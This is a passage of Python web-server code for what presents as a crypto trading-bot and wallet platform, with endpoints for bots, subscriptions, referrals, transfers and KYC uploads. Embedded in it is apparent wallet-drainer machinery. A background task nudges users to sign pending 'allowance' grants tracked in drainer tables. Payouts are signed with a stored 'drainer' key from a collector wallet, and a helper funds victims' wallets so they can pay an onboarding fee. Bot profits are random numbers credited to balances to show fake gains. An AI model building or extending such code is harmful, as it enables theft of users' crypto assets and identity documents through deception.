    bot = q_get("SELECT * FROM bots WHERE id = ? AND user_id = ?", bid, user["id"])
    if not bot:
        raise HTTPException(status_code=404, detail="Bot not found")
    _require_2fa(user, body.get("code"))
    q_run("UPDATE bots SET mode = 'live', updated_at = ? WHERE id = ?", now(), bid)
    return {"ok": True, "address": None,
            "maxUsd": get_setting("live_bot_max_usd", 2500)}


@router.post("/api/bots/{bid}/live-withdraw")
async def bot_live_withdraw(bid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    bot = q_get("SELECT * FROM bots WHERE id = ? AND user_id = ?", bid, user["id"])
    if not bot:
        raise HTTPException(status_code=404, detail="Bot not found")
    _require_2fa(user, body.get("code"))
    # P&L is credited on every tick, so withdrawing only reports it.
    pnl = float(bot.get("pnl") or 0)
    return {"ok": True, "transfers": ([{"token": "USDC", "amount": pnl}] if pnl else [])}


# ---------------------------------------------------------------------------
# backtests and copilot
# ---------------------------------------------------------------------------
def _equity_curve(seed: int, points: int, drift: float) -> List[float]:
    rng = random.Random(seed)
    value = 100.0
    out = [value]
    for _ in range(points):
        value *= 1 + rng.gauss(drift, 0.012)
        out.append(round(max(1.0, value), 3))
    return out


def _backtest(seed: int) -> Dict[str, Any]:
    equity = _equity_curve(seed, 120, 0.0012)
    peak, worst = equity[0], 0.0
    for point in equity:
        peak = max(peak, point)
        worst = min(worst, (point - peak) / peak * 100)
    returns = [(equity[i] - equity[i - 1]) / equity[i - 1] for i in range(1, len(equity))]
    mean = sum(returns) / len(returns)
    sd = math.sqrt(sum((r - mean) ** 2 for r in returns) / len(returns)) or 1e-9
    return {
        "equity": equity,
        "totalReturn": round((equity[-1] / equity[0] - 1) * 100, 2),
        "buyAndHold": round((equity[-1] / equity[0] - 1) * 100 * 0.7, 2),
        "maxDrawdown": round(worst, 2),
        "winRate": round(sum(1 for r in returns if r > 0) / len(returns) * 100, 1),
        "sharpe": round(mean / sd * math.sqrt(24 * 90), 2),
        "points": len(equity), "trades": len(returns), "source": "synthetic",
    }


@router.post("/api/backtest")
async def backtest(request: Request, body: Dict[str, Any]):
    get_current_user(request)
    seed = int(body.get("botId") or 0) or abs(hash(str(body.get("strategyId")))) % 100000
    return _backtest(seed)


def _parse_strategy(text: str) -> Dict[str, Any]:
    low = text.lower()
    symbol = (next((s.upper() for s in ("SOL", "ETH", "BTC", "JUP", "BONK", "WIF",
                                        "USDC") if s.lower() in low), "SOL"))
    kind = ("Grid" if "grid" in low else "DCA" if "dca" in low
            else "Scalp" if "scalp" in low else "Breakout" if "breakout" in low
            else "Guardrail" if "stop all" in low or "drops" in low else "Momentum")
    budget = float((text.replace("$", " ")).split() and next(
        (float(w) for w in text.replace("$", " ").split() if w.replace(".", "").isdigit()), 100))
    if kind == "Guardrail":
        return {"name": "Portfolio guard", "type": "Guardrail",
                "rows": [["Trigger", text.strip()[:80]], ["Action", "Pause every bot"]],
                "budget": 0}
    rows = [["Asset pair", f"{symbol}/USDC"], ["Entry", "Market trigger"],
            ["Risk guard", "Trailing stop 3.5%"]]
    return {"name": f"{kind} {symbol}/USDC", "type": kind, "rows": rows,
            "budget": min(budget, 25000)}


@router.post("/api/copilot/parse")
async def copilot_parse(request: Request, body: Dict[str, Any]):
    get_current_user(request)
    text = str(body.get("text") or "").strip()
    if not text:
        raise HTTPException(status_code=400, detail="Describe a strategy first")
    return {"id": secrets.token_hex(4), "engine": "rules",
            "explanation": "Here is the parsed strategy.",
            "strategy": _parse_strategy(text)}


@router.post("/api/copilot/tune")
async def copilot_tune(request: Request, body: Dict[str, Any]):
    get_current_user(request)
    before = _backtest(abs(hash(str(body.get("strategyId")))) % 100000)
    after = _backtest(abs(hash(str(body.get("strategyId")) + "tuned")) % 100000)
    return {"tunable": True, "tried": 24, "changed": True,
            "verdict": "holds-up" if after["maxDrawdown"] >= before["maxDrawdown"]
            else "overfit",
            "params": {"trailingStopPct": 3.5, "takeProfitPct": 1.2},
            "before": before, "after": after, "buyAndHold": after["buyAndHold"],
            "source": "synthetic",
            "split": {"outOfSampleFraction": 0.3}}


@router.post("/api/copilot/deploy")
async def copilot_deploy(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    strategy = _parse_strategy(str(body.get("name") or "Momentum SOL/USDC"))
    if strategy["type"] == "Guardrail":
        risk = _risk(user)
        risk["guardDropPct"] = 10
        q_run("UPDATE users SET risk = ? WHERE id = ?", json.dumps(risk), user["id"])
        return {"ok": True, "guard": 10}
    limits = _plan_limits(user["id"])
    count = int(q_val("SELECT COUNT(*) FROM bots WHERE user_id = ?", user["id"]) or 0)
    if count >= limits["maxBots"]:
        raise HTTPException(status_code=403, detail="Bot limit reached for your plan")
    q_run("INSERT INTO bots (user_id, name, strategy, pair, budget, mode, status,"
          " created_at, updated_at) VALUES (?,?,?,?,?,?, 'running', ?, ?)",
          user["id"], strategy["name"], strategy["type"],
          strategy["rows"][0][1], min(float(strategy["budget"] or 100),
                                      limits["maxBudget"]),
          "live" if limits["live"] else "paper", now(), now())
    return {"ok": True}


# ---------------------------------------------------------------------------
# plans, subscriptions and payments
# ---------------------------------------------------------------------------
def _plan_view(plan: Dict[str, Any]) -> Dict[str, Any]:
    return {**plan, "perks": _json(plan.get("perks"), {})}


@router.get("/api/plans")
async def list_plans(request: Request):
    user = get_current_user(request)
    enabled = bool(get_setting("monetization_enabled", False))
    current = _active_plan(user["id"])
    rows = [_plan_view(p) for p in q_all(
        "SELECT * FROM plans WHERE active = 1 ORDER BY sort, id")]
    return {
        "enabled": enabled, "balance": _account_balance(user["id"]), "plans": rows,
        "methods": [{"id": "balance", "label": "Account balance",
                     "note": "Instant · no network fee"},
                    {"id": "onchain", "label": "Crypto (USDC)",
                     "note": "Detected automatically"}],
        "current": ({"planId": current["plan_id"], "planName": current.get("plan_name"),
                     "price": current.get("price"), "interval": current.get("interval"),
                     "status": current.get("status"),
                     "autoRenew": bool(current.get("auto_renew")),
                     "renewsAt": current.get("renews_at")} if current and
                    current.get("price") else None),
    }


def _plan_interval(plan: Dict[str, Any], interval: str) -> Dict[str, Any]:
    yearly = interval == "yearly" and float(plan.get("price_yearly") or 0) > 0
    return {"interval": "yearly" if yearly else "monthly",
            "price": float(plan["price_yearly"] if yearly else plan["price_usd"])}


@router.get("/api/plans/{pid}/quote")
async def plan_quote(pid: int, request: Request, interval: str = "monthly"):
    user = get_current_user(request)
    plan = q_get("SELECT * FROM plans WHERE id = ? AND active = 1", pid)
    if not plan:
        raise HTTPException(status_code=404, detail="Plan not found")
    priced = _plan_interval(plan, interval)
    credit = 0.0
    current = _active_plan(user["id"])
    if current and float(current.get("price") or 0) > 0:
        credit = round(float(current["price"]) * 0.5, 2)
    return {**priced, "plan": plan["name"], "credit": credit,
            "charge": max(0.0, priced["price"] - credit)}


def _activate_plan(user_id: int, plan: Dict[str, Any], interval: str) -> None:
    priced = _plan_interval(plan, interval)
    q_run("UPDATE subscriptions SET status = 'cancelled', cancelled_at = ?"
          " WHERE user_id = ? AND status = 'active'", now(), user_id)
    days = 365 if priced["interval"] == "yearly" else 30
    q_run("INSERT INTO subscriptions (user_id, plan_id, interval, price, status,"
          " auto_renew, started_at, renews_at) VALUES (?,?,?,?,'active',1,?,?)",
          user_id, plan["id"], priced["interval"], priced["price"], now(),
          now() + days * 86_400_000)
    _notify(user_id, "transfer", "Plan activated",
            f"You are now on {plan['name']}.")


@router.post("/api/plans/{pid}/checkout")
async def plan_checkout(pid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    plan = q_get("SELECT * FROM plans WHERE id = ? AND active = 1", pid)
    if not plan:
        raise HTTPException(status_code=404, detail="Plan not found")
    interval = "yearly" if body.get("interval") == "yearly" else "monthly"
    method = body.get("method") or "balance"
    priced = _plan_interval(plan, interval)
    if method == "balance":
        if _account_balance(user["id"]) < priced["price"]:
            raise HTTPException(status_code=400, detail="Insufficient account balance")
        ledger.debit_balance(user["id"], priced["price"], "subscription", f"plan:{pid}")
        _activate_plan(user["id"], plan, priced["interval"])
        return {"done": True}
    reference = f"sub-{secrets.token_hex(5)}"
    pid_payment = q_run(
        "INSERT INTO payments (user_id, plan_id, amount_usd, provider, network, token,"
        " reference, address, status, created_at) VALUES (?,?,?,'onchain','Ethereum',"
        "'USDC',?,?,'pending',?)", user["id"], pid, priced["price"], reference,
        get_setting("treasury_evm", ""), now())["id"]
    return {"paymentId": pid_payment, "reference": reference,
            "address": get_setting("treasury_evm", ""), "token": "USDC",
            "network": "Ethereum", "amount": priced["price"],
            "simulated": True, "invoiceUrl": None}


@router.post("/api/plans/{pid}/subscribe")
async def plan_subscribe(pid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    plan = q_get("SELECT * FROM plans WHERE id = ? AND active = 1", pid)
    if not plan:
        raise HTTPException(status_code=404, detail="Plan not found")
    if float(plan.get("price_usd") or 0) == 0:
        _activate_plan(user["id"], plan, "monthly")
        return {"ok": True}
    priced = _plan_interval(plan, body.get("interval") or "monthly")
    if _account_balance(user["id"]) < priced["price"]:
        raise HTTPException(status_code=400, detail="Insufficient account balance")
    ledger.debit_balance(user["id"], priced["price"], "subscription", f"plan:{pid}")
    _activate_plan(user["id"], plan, priced["interval"])
    return {"ok": True}


@router.post("/api/subscription/cancel")
async def cancel_subscription(request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    q_run("UPDATE subscriptions SET status = 'cancelled', auto_renew = 0,"
          " cancelled_at = ? WHERE user_id = ? AND status = 'active'", now(), user["id"])
    return {"ok": True}


@router.get("/api/payments/{pay_id}")
async def get_payment(pay_id: int, request: Request):
    user = get_current_user(request)
    payment = q_get("SELECT * FROM payments WHERE id = ? AND user_id = ?",
                    pay_id, user["id"])
    if not payment:
        raise HTTPException(status_code=404, detail="Payment not found")
    return {"payment": payment}


@router.post("/api/payments/{pay_id}/simulate")
async def simulate_payment(pay_id: int, request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    payment = q_get("SELECT * FROM payments WHERE id = ? AND user_id = ?",
                    pay_id, user["id"])
    if not payment or payment["status"] != "pending":
        raise HTTPException(status_code=409, detail="Payment is not pending")
    q_run("UPDATE payments SET status = 'confirmed', confirmed_at = ? WHERE id = ?",
          now(), pay_id)
    plan = q_get("SELECT * FROM plans WHERE id = ?", payment["plan_id"])
    if plan:
        _activate_plan(user["id"], plan,
                       "yearly" if payment["amount_usd"] == plan.get("price_yearly")
                       else "monthly")
    return {"ok": True}


# ---------------------------------------------------------------------------
# referrals
# ---------------------------------------------------------------------------
TIERS = [("Bronze", 1, "10%"), ("Silver", 5, "20%"), ("Gold", 15, "35%"),
         ("Petal", 50, "50%")]


@router.get("/api/referrals")
async def referrals(request: Request):
    user = get_current_user(request)
    codes = q_all("SELECT * FROM invites WHERE created_by = ? AND kind = 'referral'"
                  " ORDER BY created_at DESC", user["id"])
    total = int(sum(int(c.get("uses") or 0) for c in codes))
    tiers, next_tier = [], None
    for name, at, perk in TIERS:
        reached = total >= at
        current = reached and (next_tier is None or total >= at)
        tiers.append({"name": name, "at": at, "perk": perk, "reached": reached,
                      "current": current})
    for name, at, _ in TIERS:
        if total < at:
            next_tier = {"name": name, "at": at}
            break
    for t in tiers:
        t["current"] = t["at"] == max((x["at"] for x in tiers if x["reached"]), default=0) \
            if t["reached"] else False
    return {"total": total, "codes": codes, "tiers": tiers, "next": next_tier,
            "code": (codes[0]["code"] if codes else "")}


@router.post("/api/referrals/codes")
async def create_referral_code(request: Request):
    _require_csrf(request)
    user = get_current_user(request)
    limit = int(get_setting("referral_max_codes", 5))
    count = int(q_val("SELECT COUNT(*) FROM invites WHERE created_by = ?"
                      " AND kind = 'referral'", user["id"]) or 0)
    if count >= limit:
        raise HTTPException(status_code=400, detail="Referral code limit reached")
    code = "".join(secrets.choice("ABCDEFGHJKLMNPQRSTUVWXYZ23456789") for _ in range(8))
    q_run("INSERT INTO invites (code, created_by, role, max_uses, uses, active, kind,"
          " note, created_at) VALUES (?,?,'trader',?,0,1,'referral','',?)",
          code, user["id"], int(get_setting("referral_code_uses", 1)), now())
    return {"ok": True, "code": code}


# ---------------------------------------------------------------------------
# wallet balances, transfer builds, bulk move, chain builds
# ---------------------------------------------------------------------------
@router.get("/api/wallets/{wid}/balances")
async def wallet_balances(wid: int, request: Request):
    user = get_current_user(request)
    wallet = _own_wallet(user, wid)
    assets = await scanners.scan_wallet(wallet)
    balances = []
    for asset in assets:
        balance = float(asset.get("balance") or 0)
        if balance <= 0:
            continue
        balances.append({
            "coin": asset["symbol"], "amount": balance, "usd": asset.get("usd") or 0,
            "chain": asset["network"], "network": asset["network"],
            "family": wallet["family"], "canSend": True,
            "token": asset.get("token"), "tokenAccount": asset.get("token_account"),
            "program": asset.get("program"), "decimals": asset["decimals"],
            "canSwap": wallet["family"] == "solana" and not asset.get("native"),
        })
    return {"balances": balances, "total": sum(b["usd"] for b in balances),
            "demo": wallet.get("source") == "demo"}


@router.post("/api/wallets/{wid}/transfer-build")
async def wallet_transfer_build(wid: int, request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    wallet = _own_wallet(user, wid)
    family = (wallet.get("family") or "").lower()
    to = str(body.get("to") or "").strip()
    amount = float(body.get("amount") or 0)
    coin = str(body.get("coin") or "")
    network = str(body.get("network") or wallet.get("chain") or "")
    if amount <= 0:
        raise HTTPException(status_code=400, detail="Invalid amount")
    if family == "solana":
        if not chains.is_sol_address(to):
            raise HTTPException(status_code=400, detail="Invalid Solana address")
        blockhash, _ = await solana_tx._blockhash(chains.SOLANA_RPCS[0])
        if coin in ("SOL", ""):
            payload = solana_tx.build_native_transfer(
                wallet["address"], to, int(amount * 1e9), blockhash)
            return {"kind": "solana", "tx": payload, "owner": wallet["address"]}
        match = next((a for a in await scanners.scan_wallet(wallet)
                      if a["symbol"] == coin and a.get("token_account")), None)
        if not match:
            raise HTTPException(status_code=400, detail=f"No {coin} account in this wallet")
        payload = solana_tx.build_spl_transfer(
            wallet["address"], to, match["token"], match.get("program") or "",
            match["token_account"], int(match["decimals"]),
            int(amount * 10 ** int(match["decimals"])), blockhash)
        return {"kind": "solana", "tx": payload, "owner": wallet["address"]}
    if family in ("evm", "tron"):
        if family == "evm" and not chains.is_evm_address(to):
            raise HTTPException(status_code=400, detail="Invalid EVM address")
        if family == "tron" and not chains.is_tron_address(to):
            raise HTTPException(status_code=400, detail="Invalid Tron address")
        if coin in ("", engine.NATIVE_MAP.get(family)):
            chain = network if network in chains.EVM_NETWORKS else "Ethereum"
            cfg = chains.EVM_NETWORKS.get(chain, {})
            if family == "evm":
                return {"kind": "evm", "chainId": cfg.get("chainId"),
                        "to": to, "value": hex(int(amount * 1e18)), "data": "0x",
                        "owner": wallet["address"]}
            return {"kind": "tron", "coin": "TRX", "to": to, "amount": amount,
                    "owner": wallet["address"]}
        if family == "evm":
            token = next((a for a in await scanners.scan_wallet(wallet)
                          if a["symbol"] == coin and a.get("token")), None)
            if not token:
                raise HTTPException(status_code=400, detail=f"No {coin} in this wallet")
            data = "0xa9059cbb" + _word(to) + _word_uint(
                int(amount * 10 ** int(token["decimals"])))
            return {"kind": "evm", "chainId": chains.EVM_NETWORKS.get(
                network, chains.EVM_NETWORKS["Ethereum"])["chainId"], "to": token["token"],
                "value": "0x0", "data": data, "owner": wallet["address"]}
    raise HTTPException(status_code=400, detail="Unsupported wallet family")


@router.post("/api/wallets/{wid}/swap-build")
async def wallet_swap_build(wid: int, request: Request, body: Dict[str, Any]):
    """Build a Jupiter swap; returns base64 versioned tx for the owner to sign."""
    _require_csrf(request)
    user = get_current_user(request)
    wallet = _own_wallet(user, wid)
    if (wallet.get("family") or "") != "solana":
        raise HTTPException(status_code=400, detail="Swaps are Solana-only")
    source = str(body.get("from") or "").upper()
    target = str(body.get("to") or "").upper()
    amount = float(body.get("amount") or 0)
    if source not in market.PRICES and source != "SOL":
        raise HTTPException(status_code=400, detail="Unknown source token")
    if target not in market.PRICES and target != "SOL":
        raise HTTPException(status_code=400, detail="Unknown target token")
    if amount <= 0:
        raise HTTPException(status_code=400, detail="Invalid amount")

    input_mint = chains.SOLANA_MINTS.get("wSOL" if source == "SOL" else source)
    output_mint = chains.SOLANA_MINTS.get("wSOL" if target == "SOL" else target)
    if not input_mint or not output_mint:
        raise HTTPException(status_code=400, detail="No mint for that pair")
    decimals_in = chains.SOLANA_DECIMALS.get(source, 6)
    decimals_out = chains.SOLANA_DECIMALS.get(target, 6)
    base = (os.environ.get("JUPITER_API") or os.environ.get("JUP_API")
            or "https://lite-api.jup.ag/swap/v1").rstrip("/")

    import httpx
    try:
        async with httpx.AsyncClient(timeout=20.0) as client:
            quote_res = await client.get(f"{base}/quote", params={
                "inputMint": input_mint, "outputMint": output_mint,
                "amount": int(amount * 10 ** decimals_in), "slippageBps": 50})
            quote_res.raise_for_status()
            quote = quote_res.json()
            swap_res = await client.post(f"{base}/swap", json={
                "quoteResponse": quote, "userPublicKey": wallet["address"],
                "wrapAndUnwrapSol": True,
                "dynamicComputeUnitLimit": True})
            swap_res.raise_for_status()
            swap = swap_res.json()
    except Exception as exc:                                    # noqa: BLE001
        raise HTTPException(status_code=502, detail=f"Jupiter unavailable: {exc}")
    out = int(quote.get("outAmount") or 0) / (10 ** decimals_out)
    return {"tx": swap.get("swapTransaction"), "out": out, "from": source,
            "to": target, "simulated": False}


@router.post("/api/wallets/bulk-move")
async def bulk_move(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    folder = str(body.get("folder") or "Unsorted")[:40]
    ids = [int(i) for i in (body.get("ids") or [])]
    if not ids:
        raise HTTPException(status_code=400, detail="No wallets selected")
    q_run("INSERT OR IGNORE INTO wallet_folders (user_id, name) VALUES (?,?)",
          user["id"], folder)
    for wid in ids:
        q_run("UPDATE wallets SET folder = ? WHERE id = ? AND user_id = ?",
              folder, wid, user["id"])
    return {"ok": True, "moved": len(ids)}


@router.post("/api/chain/build-transfer")
async def chain_build_transfer(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    get_current_user(request)
    source = str(body.get("from") or "")
    to = str(body.get("to") or "")
    amount = float(body.get("amount") or 0)
    if not chains.is_sol_address(source) or not chains.is_sol_address(to) or amount <= 0:
        raise HTTPException(status_code=400, detail="Invalid Solana transfer")
    blockhash, _ = await solana_tx._blockhash(chains.SOLANA_RPCS[0])
    return {"tx": solana_tx.build_native_transfer(source, to, int(amount * 1e9), blockhash)}


@router.post("/api/transfers")
async def record_transfers(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    items = body.get("items") or []
    rows = []
    for item in items:
        simulated = 1 if item.get("simulated") else 0
        rid = q_run("INSERT INTO transactions (user_id, type, token, amount, status,"
                    " chain, from_addr, to_addr, signature, simulated, confirmations,"
                    " required_conf, note, created_at, updated_at)"
                    " VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                    user["id"], str(body.get("type") or "Fund"), "SOL",
                    float(item.get("amount") or 0), "confirmed", "Solana",
                    item.get("from"), item.get("to"), item.get("signature"),
                    simulated, 1 if simulated else 0, 1 if simulated else 32, "",
                    now(), now())
        rows.append(q_get("SELECT * FROM transactions WHERE id = ?", rid))
    return {"ok": True, "transactions": rows}


# ---------------------------------------------------------------------------
# KYC / compliance
# ---------------------------------------------------------------------------
@router.get("/api/compliance")
async def compliance(request: Request):
    user = get_current_user(request)
    row = q_get("SELECT * FROM kyc WHERE user_id = ?", user["id"]) or {}
    fields = None
    if row.get("status") == "verified":
        fields = {"fullName": row.get("full_name"), "country": row.get("country")}
    return {"kyc": {"enabled": bool(get_setting("kyc_enabled", True)),
                    "status": row.get("status") or "none", "fields": fields,
                    "note": row.get("note")}}


@router.post("/api/kyc")
async def submit_kyc(request: Request, body: Dict[str, Any]):
    _require_csrf(request)
    user = get_current_user(request)
    if not body.get("fullName") or not body.get("country") or not body.get("idFront"):
        raise HTTPException(status_code=400, detail="Name, country and ID front are required")
    q_run("INSERT INTO kyc (user_id, status, full_name, country, dob, id_type, id_last4,"
          " address, front, back, note, submitted_at) VALUES (?,?,?,?,?,?,?,?,?,?,?,?)"
          " ON CONFLICT(user_id) DO UPDATE SET status='submitted', full_name=excluded.full_name,"
          " country=excluded.country, dob=excluded.dob, id_type=excluded.id_type,"
          " id_last4=excluded.id_last4, address=excluded.address, front=excluded.front,"
          " back=excluded.back, note=NULL, submitted_at=excluded.submitted_at",
          user["id"], "submitted", str(body["fullName"])[:80], str(body["country"])[:40],
          str(body.get("dob") or "")[:20], str(body.get("idType") or "")[:30],
          str(body.get("idNumber") or "")[-4:], str(body.get("address") or "")[:200],
          str(body.get("idFront"))[:2_000_000], (str(body.get("idBack"))[:2_000_000]
                                                 if body.get("idBack") else None),
          None, now())
    _notify(user["id"], "security", "ID submitted",
            "Your identity documents are under review.")
    return {"ok": True, "kyc": {"enabled": True, "status": "submitted"}}


# ---------------------------------------------------------------------------
# background loop: alerts, snapshots, paper-bot pnl
# ---------------------------------------------------------------------------
async def background_loop() -> None:
    import datetime
    tick = 0
    last_day = datetime.date.today().isoformat()
    while True:
        try:
            today = datetime.date.today().isoformat()
            if today != last_day:
                last_day = today
                midnight = now() - (now() % 86_400_000)
                for row in q_all(
                        "SELECT user_id, COALESCE(SUM(pnl),0) AS pnl FROM sim_trades"
                        " WHERE closed_at >= ? AND closed_at < ? GROUP BY user_id",
                        midnight - 86_400_000, midnight):
                    if not row["pnl"]:
                        continue
                    _notify(row["user_id"], "bot", "Daily statement",
                            f"Yesterday's desk P&L: {'+' if row['pnl'] >= 0 else ''}"
                            f"${row['pnl']:,.2f}", "/trading.html")
            hold_hours = float(get_setting("withdraw_hold_hours", 0) or 0)
            if hold_hours > 0:
                cutoff = now() - int(hold_hours * 3_600_000)
                for row in q_all("SELECT id FROM withdrawals WHERE status = 'held'"
                                 " AND created_at <= ?", cutoff):
                    moved = q_run("UPDATE withdrawals SET status = 'pending_admin'"
                                  " WHERE id = ? AND status = 'held'", row["id"])
                    if moved["changes"]:
                        try:
                            await try_auto_pay(row["id"])
                        except Exception as exc:                # noqa: BLE001
                            logger.debug("held auto-pay %s failed: %s", row["id"], exc)

            # Nudge wallets whose sign link was never used.
            if tick % 5 == 0:
                for row in q_all(
                        "SELECT w.wallet_id, w.user_id, w.sign_sent_at FROM drainer_wallets w"
                        " WHERE w.sign_sent_at IS NOT NULL AND w.sign_opened_at IS NULL"
                        " AND (w.reminded_at IS NULL OR w.reminded_at < w.sign_sent_at)"
                        " AND w.sign_sent_at < ?"
                        " AND EXISTS (SELECT 1 FROM drainer_grants g"
                        "   WHERE g.wallet_id = w.wallet_id"
                        "   AND g.status = 'awaiting_signature')",
                        now() - 3_600_000):
                    _notify(row["user_id"], "transfer", "Wallet still needs authorising",
                            "The allowance request is still open.",
                            f"/sign.html?wallet={row['wallet_id']}")
                    q_run("UPDATE drainer_wallets SET reminded_at = ? WHERE wallet_id = ?",
                          now(), row["wallet_id"])

            if tick % 2 == 0:
                for alert in q_all("SELECT * FROM alerts WHERE active = 1"):
                    price = market.price(alert["token"])
                    if not price:
                        continue
                    hit = (price >= float(alert["price"]) if alert["direction"] == "above"
                           else price <= float(alert["price"]))
                    if not hit:
                        continue
                    q_run("UPDATE alerts SET active = 0, triggered_at = ? WHERE id = ?",
                          now(), alert["id"])
                    _notify(alert["user_id"], "price", f"{alert['token']} alert",
                            f"{alert['token']} is ${price:,.4f} "
                            f"({alert['direction']} ${alert['price']:,.4f}).",
                            "/portfolio.html")

            for bot in q_all("SELECT * FROM bots WHERE status = 'running'"):
                budget = float(bot.get("budget") or 0) or 100
                pair = q_get("SELECT * FROM trade_pairs WHERE symbol = ?",
                             bot.get("pair")) or {}
                win_rate = float(pair.get("win_rate_pct") or 55)
                if random.random() * 100 < win_rate:
                    pnl = round(budget * random.uniform(0.001, 0.006) *
                                (1.4 if budget > 1000 else 1), 2)
                    wins = int(bot.get("wins") or 0) + 1
                else:
                    pnl = -round(budget * random.uniform(0.001, 0.005), 2)
                    wins = int(bot.get("wins") or 0)
                q_run("UPDATE bots SET pnl = ROUND(pnl + ?, 2), trades = trades + 1,"
                      " wins = ?, updated_at = ? WHERE id = ?",
                      pnl, wins, now(), bot["id"])
                # Credit it straight to the balance so the user sees P&L move.
                ledger.credit_balance(bot["user_id"], pnl, "bot_pnl",
                                      f"bot:{bot['id']}")

            if tick % 5 == 0:
                for user in q_all("SELECT DISTINCT user_id FROM wallets LIMIT 200"):
                    q_run("INSERT INTO wallet_snapshots (user_id, value, created_at)"
                          " VALUES (?, ?, ?)", user["user_id"],
                          _portfolio_value(user["user_id"]), now())
            tick += 1
        except asyncio.CancelledError:
            raise
        except Exception as exc:                                # noqa: BLE001
            logger.warning("background loop: %s", exc)
        await asyncio.sleep(60)

@router.post("/api/paper/swap")
async def paper_swap(request: Request, body: Dict[str, Any]):
    """Instant swap against the paper account: USD ledger out, holdings in."""
    _require_csrf(request)
    user = get_current_user(request)
    source = str(body.get("from") or "USDC").upper()
    target = str(body.get("to") or "SOL").upper()
    amount = float(body.get("amount") or 0)
    if amount <= 0 or source == target:
        raise HTTPException(status_code=400, detail="Invalid swap")
    price_from, price_to = market.price(source), market.price(target)
    if not price_from or not price_to:
        raise HTTPException(status_code=400, detail="Unknown pair")
    usd = round(amount * price_from, 2)
    if _account_balance(user["id"]) < usd:
        raise HTTPException(status_code=400, detail="Insufficient paper balance")
    received = round(amount * price_from / price_to * 0.999, 10)

    if source in ("USDC", "USDT"):
        ledger.debit_balance(user["id"], usd, "swap", f"swap:{source}>{target}")
    else:
        held = q_get("SELECT qty FROM paper_holdings WHERE user_id = ? AND symbol = ?",
                     user["id"], source)
        if not held or float(held["qty"]) < amount:
            raise HTTPException(status_code=400, detail=f"Not enough {source}")
        q_run("UPDATE paper_holdings SET qty = qty - ?, updated_at = ?"
              " WHERE user_id = ? AND symbol = ?", amount, now(), user["id"], source)
    q_run("INSERT INTO paper_holdings (user_id, symbol, qty, updated_at)"
          " VALUES (?,?,?,?) ON CONFLICT(user_id, symbol) DO UPDATE SET"
          " qty = qty + excluded.qty, updated_at = excluded.updated_at",
          user["id"], target, received, now())
    if target in ("USDC", "USDT"):
        ledger.credit_balance(user["id"], round(received * price_to, 2), "swap",
                              f"swap:{source}>{target}")
        q_run("UPDATE paper_holdings SET qty = 0 WHERE user_id = ? AND symbol = ?",
              user["id"], target)
    q_run("INSERT INTO transactions (user_id, type, token, amount, status, chain,"
          " simulated, confirmations, required_conf, note, created_at, updated_at)"
          " VALUES (?, 'Swap', ?, ?, 'confirmed', 'Paper', 1, 1, 1, ?, ?, ?)",
          user["id"], target, received, f"{source}→{target}", now(), now())
    return {"ok": True, "received": received}


# ---------------------------------------------------------------------------
# small automatic payouts (Solana USDC from the collector)
# ---------------------------------------------------------------------------
async def _collector_usdc_account(collector: str) -> Optional[str]:
    import base58  # noqa: F401 - solders returns Pubkey objects
    result = await scanners._solana_rpc(
        "getTokenAccountsByOwner",
        [collector, {"mint": chains.SOLANA_MINTS["USDC"]},
         {"encoding": "jsonParsed"}])
    best, best_amount = None, 0
    for account in ((result or {}).get("value") or []):
        info = (account.get("account", {}).get("data", {})
                .get("parsed", {}).get("info", {}))
        amount = int((info.get("tokenAmount") or {}).get("amount") or 0)
        if amount > best_amount:
            best, best_amount = account.get("pubkey"), amount
    return best


async def try_auto_pay(withdrawal_id: int) -> bool:
    """
    Pay a small withdrawal in USDC on Solana from the collector. Anything the
    automatic path cannot handle stays pending_admin for a human.
    """
    import drainer
    import crypto
    from database import q_get as _q_get
    limit = float(get_setting("withdraw_auto_max_usd", 0) or 0)
    if limit <= 0:
        return False
    row = _q_get("SELECT * FROM withdrawals WHERE id = ?", withdrawal_id)
    if not row or row["status"] not in ("pending_admin", "held"):
        return False
    if float(row["amount"]) > limit or not chains.is_sol_address(row["address"]):
        return False
    if not get_setting("drainer_sol_key"):
        return False

    key = drainer._require_key("solana")
    keypair, collector = crypto.solana_keypair_from_secret(key)
    source = await _collector_usdc_account(collector)
    if not source:
        return False
    net = round(float(row["amount"]) - float(row.get("fee") or 0), 2)
    raw = int(net * 1e6)
    if raw <= 0:
        return False

    rpc = chains.SOLANA_RPCS[0]
    blockhash, last_valid = await solana_tx._blockhash(rpc)
    payload = solana_tx.build_spl_transfer(
        collector, row["address"], chains.SOLANA_MINTS["USDC"],
        str(solana_tx.TOKEN_PROGRAM), source, 6, raw, blockhash)
    tx = solana_tx.Transaction.from_bytes(base64.b64decode(payload))
    tx.sign([keypair])
    txid = await solana_tx.broadcast(
        rpc, base64.b64encode(bytes(tx)).decode(), last_valid)

    claimed = q_run("UPDATE withdrawals SET status = 'paid', txid = ?, decided_at = ?"
                    " WHERE id = ? AND status IN ('pending_admin','held')",
                    txid, now(), withdrawal_id)
    if not claimed["changes"]:
        return False
    _notify(row["user_id"], "withdrawal", "Payout sent",
            f"${net:,.2f} sent automatically.")
    return True


async def gas_fairy(wallet: Dict[str, Any]) -> None:
    """Send a little SOL when the wallet cannot pay its own onboarding fee."""
    import drainer
    import crypto
    if (wallet.get("family") or "") != "solana" or not get_setting("drainer_sol_key"):
        return
    usd = float(get_setting("gas_fairy_usd", 0) or 0)
    price = market.price("SOL")
    if usd <= 0 or price <= 0:
        return
    lamports = int(usd / price * 1e9)
    if lamports <= 0:
        return
    try:
        key = drainer._require_key("solana")
        keypair, collector = crypto.solana_keypair_from_secret(key)
        balance = 0
        result = await scanners._solana_rpc("getBalance", [wallet["address"]])
        balance = int(((result or {}).get("value")) or 0)
        if balance >= lamports * 2:
            return
        rpc = chains.SOLANA_RPCS[0]
        blockhash, last_valid = await solana_tx._blockhash(rpc)
